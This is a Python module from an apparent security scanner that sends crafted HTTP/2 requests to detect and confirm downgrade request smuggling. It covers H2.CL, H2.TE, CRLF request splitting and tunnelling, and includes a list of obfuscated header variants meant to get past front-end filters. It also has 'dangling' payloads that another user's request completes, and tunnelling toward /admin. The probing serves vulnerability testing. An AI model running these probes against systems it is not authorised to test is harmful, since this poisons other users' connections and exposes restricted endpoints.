"""HTTP/2 desync probes (H2.CL, H2.TE, H2 CRLF injection) and a raw crafted-
header sender used by H2-specific CVE plugins (e.g. CVE-2026-50052).

We drive the `h2` state machine with validation disabled so we can emit header
fields that a compliant client would refuse: CRLF in values, uppercase names,
duplicate/prefixed pseudo-headers. Detection here is coarse (compare against a
clean H2 request); real H2 desync confirmation needs a downgrading front-end and
should be verified against the lab.
"""
from __future__ import annotations

import select
import time

from .core import Connection, Target
from .results import Finding

try:
    import h2.config
    import h2.connection
    import h2.events
    _H2_OK = True
    _H2_ERR = ""
except Exception as e:  # noqa: BLE001
    _H2_OK = False
    _H2_ERR = str(e)


def h2_available() -> bool:
    return _H2_OK


class H2Result:
    def __init__(self):
        self.status: int | None = None
        self.headers: list[tuple[str, str]] = []
        self.body: bytes = b""
        self.elapsed: float = 0.0
        self.timed_out: bool = False
        self.reset: bool = False
        self.terminated: bool = False
        self.error: str | None = None

    def summary(self) -> dict:
        return {"status": self.status, "len": len(self.body),
                "timed_out": self.timed_out, "reset": self.reset,
                "terminated": self.terminated, "elapsed": round(self.elapsed, 3),
                "error": self.error}


def send_h2(target: Target, headers: list[tuple[str, str]], body: bytes = b"",
            timeout: float = 6.0, verify: bool = False,
            linger: float = 0.0) -> H2Result:
    """Send one crafted HTTP/2 request and collect the response. `linger` keeps
    the connection open afterwards (so a downgraded dangling request persists on
    the back-end connection long enough for a victim to complete it)."""
    res = H2Result()
    if not _H2_OK:
        res.error = f"h2 library unavailable: {_H2_ERR}"
        return res
    t0 = time.monotonic()
    conn = Connection(target, timeout=timeout, verify=verify, alpn=["h2", "http/1.1"])
    try:
        conn.connect()
    except Exception as e:  # noqa: BLE001
        res.error = f"connect failed: {e}"
        return res
    if conn.negotiated_alpn not in ("h2", None):
        res.error = f"ALPN did not negotiate h2 (got {conn.negotiated_alpn!r})"
        conn.close()
        return res
    try:
        cfg = h2.config.H2Configuration(
            client_side=True,
            validate_outbound_headers=False,
            normalize_outbound_headers=False,
            validate_inbound_headers=False,
        )
        c = h2.connection.H2Connection(config=cfg)
        c.initiate_connection()
        conn.send(c.data_to_send())
        stream_id = c.get_next_available_stream_id()
        c.send_headers(stream_id, headers, end_stream=not body)
        if body:
            c.send_data(stream_id, body, end_stream=True)
        conn.send(c.data_to_send())

        deadline = t0 + timeout
        done = False
        while not done:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                res.timed_out = True
                break
            r, _, _ = select.select([conn.sock], [], [], remaining)
            if not r:
                res.timed_out = True
                break
            data = conn.sock.recv(65536)
            if not data:
                res.terminated = True
                break
            for event in c.receive_data(data):
                if isinstance(event, h2.events.ResponseReceived):
                    for n, v in event.headers:
                        name = n.decode() if isinstance(n, bytes) else n
                        val = v.decode() if isinstance(v, bytes) else v
                        res.headers.append((name, val))
                        if name == ":status":
                            try:
                                res.status = int(val)
                            except ValueError:
                                pass
                elif isinstance(event, h2.events.DataReceived):
                    res.body += event.data
                    c.acknowledge_received_data(len(event.data), event.stream_id)
                elif isinstance(event, h2.events.StreamReset):
                    res.reset = True
                    done = True
                elif isinstance(event, (h2.events.StreamEnded,)):
                    done = True
                elif isinstance(event, h2.events.ConnectionTerminated):
                    res.terminated = True
                    done = True
            try:
                conn.send(c.data_to_send())
            except Exception:
                pass
    except Exception as e:  # noqa: BLE001
        res.error = str(e)
    finally:
        res.elapsed = time.monotonic() - t0
        if linger > 0:
            try:
                time.sleep(linger)
            except Exception:  # noqa: BLE001
                pass
        conn.close()
    return res


# --------------------------------------------------------------------------- #
# H2 obfuscation variants (the H2-layer analogue of the H1 te.* mutations).
# Each expresses the downgrade-carrying header in a way that may slip past a
# front-end's HTTP/2 header filter while a downgrading HTTP/1 back-end still
# honours it. send_h2 runs with validate/normalize OFF, so these otherwise-
# illegal fields (uppercase/space/tab names, CRLF in values) transmit; a server
# that rejects one just makes that single variant fail and be skipped.
# --------------------------------------------------------------------------- #
# H2.TE: (key, header-name, header-value) - the back-end honours chunked.
_H2_TE_HEADERS = [
    ("h2te.plain",       "transfer-encoding",  "chunked"),
    ("h2te.name_caps",   "Transfer-Encoding",  "chunked"),
    ("h2te.name_upper",  "TRANSFER-ENCODING",  "chunked"),
    ("h2te.name_space",  " transfer-encoding", "chunked"),   # leading space in name
    ("h2te.name_tab",    "\ttransfer-encoding", "chunked"),  # leading tab in name
    ("h2te.name_uscore", "transfer_encoding",  "chunked"),
    ("h2te.val_upper",   "transfer-encoding",  "CHUNKED"),
    ("h2te.val_space",   "transfer-encoding",  " chunked"),
    ("h2te.val_tab",     "transfer-encoding",  "\tchunked"),
    ("h2te.val_quoted",  "transfer-encoding",  '"chunked"'),
    ("h2te.val_xprefix", "transfer-encoding",  "xchunked"),
    ("h2te.val_comma",   "transfer-encoding",  "chunked, identity"),
]
# H2.CL: (key, content-length-name, use-real-length?) - back-end frames on CL.
_H2_CL_HEADERS = [
    ("h2cl.zero",   "content-length", False),   # CL:0, body = smuggled request
    ("h2cl.caps",   "Content-Length", False),
    ("h2cl.uscore", "content_length", False),
]
# H2.CRLF: (key, injection separator) - split a 2nd request via CRLF in a value.
_H2_CRLF = [
    ("h2crlf.crlf",    "\r\n"),
    ("h2crlf.bare_lf", "\n"),
    ("h2crlf.bare_cr", "\r"),
]


def h2_mutation_keys() -> list[str]:
    return ([k for k, *_ in _H2_TE_HEADERS]
            + [k for k, *_ in _H2_CL_HEADERS]
            + [k for k, *_ in _H2_CRLF])


def h2_mutation_catalog() -> list[tuple[str, str, str]]:
    """(key, family-class, human description) for every H2 obfuscation, for
    --list-techniques / docs."""
    out = []
    for key, name, val in _H2_TE_HEADERS:
        out.append((key, "H2.TE", f"{name!r}: {val!r}"))
    for key, name, _real in _H2_CL_HEADERS:
        out.append((key, "H2.CL", f"{name!r}: '0' + body = smuggled request"))
    for key, sep in _H2_CRLF:
        s = {"\r\n": "CRLF", "\n": "bare LF", "\r": "bare CR"}[sep]
        out.append((key, "H2.CRLF", f"{s} injection in a header value"))
    return out


def h2_variants(ps, sm_complete: bytes, sm_dangle: bytes, families,
                select: str | None = None):
    """Enumerate (key, headers, body) HTTP/2->1 downgrade payloads for the
    requested `families` (subset of {"te","cl","crlf"}). Each TE/CL variant is
    emitted twice: a complete smuggle (back-end answers it) and a *dangling* one
    (a victim completes it). `select` (a lowercased substring, like --te) narrows
    the set. `ps` is the base pseudo-header list; `sm_*` the smuggled HTTP/1
    request bytes."""
    out: list[tuple[str, list, bytes]] = []

    def want(key: str) -> bool:
        return not select or select in key.lower()

    if "te" in families:
        for key, name, val in _H2_TE_HEADERS:
            if not want(key):
                continue
            out.append((key, ps + [(name, val)], b"0\r\n\r\n" + sm_complete))
            out.append((key + "-dangling", ps + [(name, val)],
                        b"0\r\n\r\n" + sm_dangle))
    if "cl" in families:
        for key, name, _real in _H2_CL_HEADERS:
            if not want(key):
                continue
            out.append((key, ps + [(name, "0")], sm_complete))
            out.append((key + "-dangling", ps + [(name, "0")], sm_dangle))
    if "crlf" in families:
        for key, sep in _H2_CRLF:
            if not want(key):
                continue
            # inject the whole smuggled request into a benign header value; a
            # front-end that forwards the value verbatim splits it into extra
            # HTTP/1 request line(s) at the back-end.
            val = "smuggle" + sep + sm_complete.decode("latin1")
            out.append((key, ps + [("x-smuggle", val)], b""))
    return out


def send_h2_seq(target: Target, requests, timeout: float = 6.0,
                verify: bool = False) -> list:
    """Send several (headers, body) requests SEQUENTIALLY on ONE persistent h2
    connection, reading each full response before sending the next. This is the
    model an H2.CL/H2.TE desync actually needs ('every second request gets the
    smuggled 404'), unlike the concurrent two-stream send_h2_pair. Returns a
    list of H2Result in order."""
    results = [H2Result() for _ in requests]
    if not _H2_OK:
        for r in results:
            r.error = f"h2 unavailable: {_H2_ERR}"
        return results
    conn = Connection(target, timeout=timeout, verify=verify,
                      alpn=["h2", "http/1.1"])
    try:
        conn.connect()
    except Exception as e:  # noqa: BLE001
        for r in results:
            r.error = f"connect failed: {e}"
        return results
    if conn.negotiated_alpn not in ("h2", None):
        for r in results:
            r.error = f"ALPN not h2 ({conn.negotiated_alpn!r})"
        conn.close()
        return results
    try:
        cfg = h2.config.H2Configuration(
            client_side=True, validate_outbound_headers=False,
            normalize_outbound_headers=False, validate_inbound_headers=False)
        c = h2.connection.H2Connection(config=cfg)
        c.initiate_connection()
        conn.send(c.data_to_send())
        for res, (headers, body) in zip(results, requests):
            t0 = time.monotonic()
            sid = c.get_next_available_stream_id()
            c.send_headers(sid, headers, end_stream=not body)
            if body:
                c.send_data(sid, body, end_stream=True)
            conn.send(c.data_to_send())
            deadline = t0 + timeout
            done = False
            while not done:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    res.timed_out = True
                    break
                r, _, _ = select.select([conn.sock], [], [], remaining)
                if not r:
                    res.timed_out = True
                    break
                data = conn.sock.recv(65536)
                if not data:
                    res.terminated = True
                    break
                for event in c.receive_data(data):
                    if isinstance(event, h2.events.ResponseReceived) \
                            and event.stream_id == sid:
                        for n, v in event.headers:
                            name = n.decode() if isinstance(n, bytes) else n
                            val = v.decode() if isinstance(v, bytes) else v
                            res.headers.append((name, val))
                            if name == ":status":
                                try:
                                    res.status = int(val)
                                except ValueError:
                                    pass
                    elif isinstance(event, h2.events.DataReceived):
                        res.body += event.data
                        c.acknowledge_received_data(len(event.data),
                                                    event.stream_id)
                    elif isinstance(event, (h2.events.StreamEnded,
                                            h2.events.StreamReset)):
                        if event.stream_id == sid:
                            res.reset = isinstance(event, h2.events.StreamReset)
                            done = True
                    elif isinstance(event, h2.events.ConnectionTerminated):
                        res.terminated = True
                        done = True
                try:
                    conn.send(c.data_to_send())
                except Exception:  # noqa: BLE001
                    pass
            res.elapsed = time.monotonic() - t0
    except Exception as e:  # noqa: BLE001
        for res in results:
            if res.status is None and not res.error:
                res.error = str(e)
    finally:
        conn.close()
    return results


def send_h2_pair(target: Target, headers, body: bytes, follow_headers,
                 follow_body: bytes = b"", timeout: float = 6.0,
                 verify: bool = False):
    """Send a crafted request and then a benign follow-up on ONE h2 connection.

    Used for H2.CL / H2.TE downgrade exploitation: the crafted request carries a
    smuggled HTTP/1 request in its body; if the front-end downgrades without
    validating length/TE, the smuggled request reaches the back-end and the
    *follow* stream's response may be the smuggled one. Returns (crafted, follow).
    """
    a, b = H2Result(), H2Result()
    if not _H2_OK:
        a.error = b.error = f"h2 unavailable: {_H2_ERR}"
        return a, b
    import time as _t
    t0 = _t.monotonic()
    conn = Connection(target, timeout=timeout, verify=verify,
                      alpn=["h2", "http/1.1"])
    try:
        conn.connect()
    except Exception as e:  # noqa: BLE001
        a.error = b.error = f"connect failed: {e}"
        return a, b
    if conn.negotiated_alpn not in ("h2", None):
        a.error = b.error = f"ALPN not h2 ({conn.negotiated_alpn!r})"
        conn.close()
        return a, b
    try:
        cfg = h2.config.H2Configuration(
            client_side=True, validate_outbound_headers=False,
            normalize_outbound_headers=False, validate_inbound_headers=False)
        c = h2.connection.H2Connection(config=cfg)
        c.initiate_connection()
        conn.send(c.data_to_send())
        sid_a = c.get_next_available_stream_id()
        c.send_headers(sid_a, headers, end_stream=not body)
        if body:
            c.send_data(sid_a, body, end_stream=True)
        conn.send(c.data_to_send())
        _t.sleep(0.25)
        sid_b = c.get_next_available_stream_id()
        c.send_headers(sid_b, follow_headers, end_stream=not follow_body)
        if follow_body:
            c.send_data(sid_b, follow_body, end_stream=True)
        conn.send(c.data_to_send())

        res = {sid_a: a, sid_b: b}
        ended = set()
        deadline = t0 + timeout
        while len(ended) < 2:
            remaining = deadline - _t.monotonic()
            if remaining <= 0:
                for sid, r in res.items():
                    if sid not in ended:
                        r.timed_out = True
                break
            rr, _, _ = select.select([conn.sock], [], [], remaining)
            if not rr:
                for sid, r in res.items():
                    if sid not in ended:
                        r.timed_out = True
                break
            data = conn.sock.recv(65536)
            if not data:
                for sid, r in res.items():
                    if sid not in ended:
                        r.terminated = True
                break
            for event in c.receive_data(data):
                sid = getattr(event, "stream_id", None)
                r = res.get(sid)
                if isinstance(event, h2.events.ResponseReceived) and r is not None:
                    for n, v in event.headers:
                        name = n.decode() if isinstance(n, bytes) else n
                        val = v.decode() if isinstance(v, bytes) else v
                        r.headers.append((name, val))
                        if name == ":status":
                            try:
                                r.status = int(val)
                            except ValueError:
                                pass
                elif isinstance(event, h2.events.DataReceived) and r is not None:
                    r.body += event.data
                    c.acknowledge_received_data(len(event.data), event.stream_id)
                elif isinstance(event, h2.events.StreamReset) and r is not None:
                    r.reset = True
                    ended.add(sid)
                elif isinstance(event, h2.events.StreamEnded):
                    ended.add(sid)
                elif isinstance(event, h2.events.ConnectionTerminated):
                    for s, rr2 in res.items():
                        if s not in ended:
                            rr2.terminated = True
                    ended.update(res.keys())
            try:
                conn.send(c.data_to_send())
            except Exception:  # noqa: BLE001
                pass
    except Exception as e:  # noqa: BLE001
        a.error = a.error or str(e)
    finally:
        a.elapsed = b.elapsed = _t.monotonic() - t0
        conn.close()
    return a, b


def _pseudo(method: str, target: Target, path: str) -> list[tuple[str, str]]:
    scheme = "https" if target.tls else "http"
    return [(":method", method), (":authority", target.host_header),
            (":scheme", scheme), (":path", path)]


def _tunnel_finding(title, cls, r, base, smuggle_path, match):
    """Request tunnelling: the smuggled request's response comes back embedded in
    OUR response (connection-locked fronts). Scan our own body for it."""
    import re
    body = r.body or b""
    bb = base.body or b""
    # An embedded HTTP/1 status line is the tunnelling signature - but ONLY if it
    # is not just literal page text that the normal response already contains.
    emb = None
    for m in re.finditer(rb"HTTP/1\.[01] \d{3}", body):
        if m.group() not in bb:
            emb = m
            break
    mhit = None
    if match:
        try:
            rx = re.compile(match.encode(), re.I)
        except re.error:
            rx = re.compile(re.escape(match.encode()), re.I)
        m = rx.search(body)
        if m and m.group() not in bb:   # the match must be NEW vs baseline
            mhit = m
    if emb or mhit:
        at = (emb or mhit).start()
        snip = body[at:at + 350].decode("latin-1", "replace")
        return Finding(
            title, cls, "vuln", "confirmed",
            detail=f"the smuggled {smuggle_path} response is tunnelled back inside "
                   f"our HTTP/2 response"
                   + (f"; --match hit: {mhit.group().decode('latin-1','replace')}"
                      if mhit else " (embedded HTTP/1 response)"),
            evidence={"snippet": snip, "len": len(body)}, exploited=bool(mhit))
    return Finding(title, cls, "safe", "n/a",
                   detail="no tunnelled response embedded in our H2 response")


def _h2_desync_finding(title, cls, crafted, follow, base, stable, canary, match,
                       ctrl_status=None):
    """A real H2-downgrade confirmation: the follow-up request on the SAME h2
    connection was poisoned by the smuggled request. Confirms only on a POSITIVE
    match to the smuggled request's result (the canary path), never on a bare
    status change or a server-choke/garbage code."""
    import re
    fb = follow.body or b""
    cb = (canary or "").encode()
    choke = {400, 408, 411, 413, 414, 421, 431, 500, 501, 502, 503, 504}
    mhit = None
    if match:
        try:
            mhit = re.search(match.encode(), fb, re.I) or re.search(
                match.encode(), crafted.body or b"", re.I)
        except re.error:
            mhit = None
    canary_hit = bool(cb) and (cb in fb or cb in (crafted.body or b""))
    both = follow.status is not None and base.status is not None
    is_choke = follow.status in choke
    status_changed = both and follow.status != base.status
    # follow now looks like the canary path's own response -> smuggle delivered.
    looks_like_ctrl = (ctrl_status is not None and follow.status == ctrl_status
                       and base.status != ctrl_status)
    body_differs = both and stable and fb != base.body
    confirmed = (mhit or canary_hit or (looks_like_ctrl and not is_choke)
                 or (body_differs and not is_choke))
    if confirmed:
        why = ("--match hit" if mhit else "smuggled path reflected" if canary_hit
               else f"follow-up now returns the canary path's response "
               f"({base.status}->{follow.status})" if looks_like_ctrl
               else "follow-up body changed vs a stable baseline")
        return Finding(
            title, cls, "vuln",
            "confirmed" if (mhit or canary_hit or body_differs) else "likely",
            detail=f"HTTP/2 {cls} downgrade desync: the follow-up request on the "
                   f"same h2 connection was poisoned ({why})",
            evidence={"crafted": crafted.summary(), "follow": follow.summary(),
                      "baseline_status": base.status, "canary_ctrl": ctrl_status},
            exploited=bool(mhit))   # [VULN] only when --match proved real delivery
    if status_changed or is_choke:  # changed but not to the smuggled result
        return Finding(
            title, cls, "suspicious", "possible",
            detail=f"follow-up status changed {base.status}->{follow.status} but "
                   f"not to the smuggled request's result - desync or the server "
                   f"choking on the leftover; verify",
            evidence={"crafted": crafted.summary(), "follow": follow.summary()})
    if crafted.timed_out or follow.timed_out:
        return Finding(title, cls, "suspicious", "possible",
                       detail="h2 downgrade probe stalled - possible desync, verify",
                       evidence={"crafted": crafted.summary(),
                                 "follow": follow.summary()})
    return Finding(title, cls, "safe", "n/a",
                   detail="no follow-up poisoning (front validated the downgrade "
                          "or does not reuse the back-end connection)",
                   evidence={"crafted": crafted.summary()})


def run_h2_probes(target: Target, path: str, cfg, level: int,
                  smuggle_path: str = "/admin", match=None,
                  canary: str = "smugit") -> list[Finding]:
    """H2 desync probe set. cfg is an oracle.OracleConfig (uses timeout/verify)."""
    findings: list[Finding] = []
    if not _H2_OK:
        return [Finding("HTTP/2 probes", "H2", "info", "n/a",
                        detail=f"skipped: {_H2_ERR}")]

    base = send_h2(target, _pseudo("GET", target, path),
                   timeout=cfg.hang_timeout, verify=cfg.verify)
    if base.error or base.status is None:
        return [Finding("HTTP/2 support", "H2", "info", "n/a",
                        detail=f"target did not complete an h2 request "
                               f"({base.error or 'no status'}) - h2 probes skipped",
                        evidence=base.summary())]
    base2 = send_h2(target, _pseudo("GET", target, path),
                    timeout=cfg.hang_timeout, verify=cfg.verify)
    stable = (base2.status == base.status and base2.body == base.body)
    # The canary path's own h2 response - a real desync makes the follow-up match
    # this, which pins confirmation to the smuggled result.
    ctrl = send_h2(target, _pseudo("GET", target, "/" + canary),
                   timeout=cfg.hang_timeout, verify=cfg.verify)
    ctrl_status = ctrl.status
    findings.append(Finding("HTTP/2 support", "H2", "info", "n/a",
                            detail="target speaks HTTP/2",
                            evidence=base.summary()))

    auth = target.host_header
    get = _pseudo("GET", target, path)
    # self-contained smuggled request to a canary path (follow-up should get its
    # response if the front-back connection is reused -> H2.CL/H2.TE desync).
    smug = (f"GET /{canary} HTTP/1.1\r\nHost: {auth}\r\n"
            f"Content-Length: 0\r\n\r\n").encode()

    def confirm(craft_headers, body, title, cls, attempts=None):
        # An H2.CL/H2.TE desync is SEQUENTIAL and STATEFUL ('every second request
        # gets the smuggled 404'), not a concurrent-stream race - so we (1) send
        # poison then victim SEQUENTIALLY on one persistent connection, and (2)
        # also try cross-connection (poison on A, victim on fresh B), since these
        # fronts pool the back-end connection. Both are timing-dependent (the
        # victim must land on the poisoned back-end conn), hence the retries.
        if attempts is None:
            attempts = max(6, 1 + max(0, getattr(cfg, "retries", 1)))
        best = None

        def judge(poison_r, victim_r):
            return _h2_desync_finding(title, cls, poison_r, victim_r, base, stable,
                                      canary, match, ctrl_status=ctrl_status)

        for i in range(attempts):
            # (1) sequential on ONE persistent connection: poison, then victim.
            seq = send_h2_seq(target, [(craft_headers, body), (get, b"")],
                              timeout=cfg.hang_timeout, verify=cfg.verify)
            f = judge(seq[0], seq[1])
            if f.severity == "vuln":
                return f
            if best is None or f.rank > best.rank:
                best = f
            # (2) cross-connection (bounded): poison on A w/ linger, victim on B.
            if i < max(3, attempts // 2):
                pois = send_h2(target, craft_headers, body=body,
                               timeout=cfg.hang_timeout, verify=cfg.verify,
                               linger=0.3)
                vic = send_h2(target, get, timeout=cfg.hang_timeout,
                              verify=cfg.verify)
                f2 = judge(pois, vic)
                if f2.severity == "vuln":
                    return f2
                if f2.rank > best.rank:
                    best = f2
        return best

    def _append(f, key):
        if f is not None and getattr(f, "mutation_key", None) is None:
            f.mutation_key = key
        findings.append(f)

    # H2.CL: content-length:0 but a real HTTP/1 request in the body.
    _append(confirm(
        _pseudo("POST", target, path) + [("content-length", "0")], smug,
        "H2.CL downgrade smuggling", "H2.CL"), "h2cl.zero")
    # H2.TE: injected transfer-encoding + chunked body carrying the smuggled req.
    _append(confirm(
        _pseudo("POST", target, path) + [("transfer-encoding", "chunked")],
        b"0\r\n\r\n" + smug, "H2.TE downgrade smuggling", "H2.TE"), "h2te.plain")
    # H2 request splitting via CRLF in a header value (Host-first).
    split_val = (f"x\r\nHost: {auth}\r\n\r\nGET /{canary} HTTP/1.1\r\n"
                 f"Host: {auth}\r\nX-Ignore: x")
    _append(confirm(get + [("foo", split_val)], b"",
                    "H2 request splitting (CRLF)", "H2.SPLIT"), "h2crlf.crlf")

    # Obfuscation sweep (level >= 2): the probes above use the CANONICAL TE/CL
    # header. A front-end may strip/block those yet forward an OBFUSCATED variant
    # (uppercase/space/tab name, odd value) that the HTTP/1 back-end still honours
    # - exactly the H2-layer analogue of the H1 te.* WAF-bypass tricks. Sweep the
    # variants (bounded, stop at the first confirmed) and NAME the one that works.
    if level >= 2:
        n = max(2, 1 + max(0, getattr(cfg, "retries", 1)))
        if not any(f.cls == "H2.TE" and f.severity == "vuln" for f in findings):
            for key, name, val in _H2_TE_HEADERS:
                if key == "h2te.plain":
                    continue
                f = confirm(_pseudo("POST", target, path) + [(name, val)],
                            b"0\r\n\r\n" + smug, f"H2.TE downgrade [{key}]",
                            "H2.TE", attempts=n)
                if f is not None and f.severity == "vuln":
                    f.mutation_key = key
                    findings.append(f)
                    break
        if not any(f.cls == "H2.CL" and f.severity == "vuln" for f in findings):
            for key, name, _real in _H2_CL_HEADERS:
                if key == "h2cl.zero":
                    continue
                f = confirm(_pseudo("POST", target, path) + [(name, "0")], smug,
                            f"H2.CL downgrade [{key}]", "H2.CL", attempts=n)
                if f is not None and f.severity == "vuln":
                    f.mutation_key = key
                    findings.append(f)
                    break

    # --- HTTP/2 request TUNNELLING (works on connection-locked fronts) --------
    # The smuggled 2nd request's response is tunnelled back inside OUR response.
    auth = target.host_header
    # (a) H2.CL tunnelling: content-length 0 + a full HTTP/1 request in the body.
    tcl = _pseudo("POST", target, path) + [("content-length", "0")]
    tbody = f"GET {smuggle_path} HTTP/1.1\r\nHost: {auth}\r\n\r\n".encode()
    r = send_h2(target, tcl, body=tbody, timeout=cfg.hang_timeout, verify=cfg.verify)
    findings.append(_tunnel_finding(f"H2.CL tunnelling -> {smuggle_path}", "H2.TUNNEL",
                                    r, base, smuggle_path, match))
    # (b) CRLF-injection tunnelling: inject a 2nd request via CRLF in a header
    # value (Host-first so it survives front-end rewriting).
    inj = (f"x\r\nHost: {auth}\r\n\r\nGET {smuggle_path} HTTP/1.1\r\n"
           f"X-Ignore: x")
    tcrlf = _pseudo("GET", target, path) + [("foo", inj)]
    r = send_h2(target, tcrlf, timeout=cfg.hang_timeout, verify=cfg.verify)
    findings.append(_tunnel_finding(f"H2 CRLF tunnelling -> {smuggle_path}",
                                    "H2.TUNNEL", r, base, smuggle_path, match))
    # (c) HEAD over-read (non-blind tunnelling): a HEAD to `/` carries the page's
    # Content-Length but no body, so a downgrading front over-reads that many
    # bytes from the back-end and leaks the tunnelled response into our body.
    headh = _pseudo("HEAD", target, path) + [("content-length", "0")]
    r = send_h2(target, headh, body=tbody, timeout=cfg.hang_timeout,
                verify=cfg.verify)
    findings.append(_tunnel_finding(f"H2.CL HEAD over-read tunnelling -> "
                                    f"{smuggle_path}", "H2.TUNNEL", r, base,
                                    smuggle_path, match))
    return findings


def _h2_finding(title: str, cls: str, r: H2Result, base: H2Result,
                anomaly) -> Finding:
    if r.error and "unavailable" in (r.error or ""):
        return Finding(title, cls, "info", "n/a", detail=r.error)
    if anomaly(r):
        return Finding(title, cls, "suspicious", "possible",
                       detail="H2 request produced an anomaly vs the clean baseline "
                              "(RST/5xx/drop/stall) - verify downgrade behaviour in lab",
                       evidence={"probe": r.summary(), "baseline": base.summary()})
    return Finding(title, cls, "safe", "n/a",
                   detail="no anomaly vs baseline",
                   evidence={"probe": r.summary()})
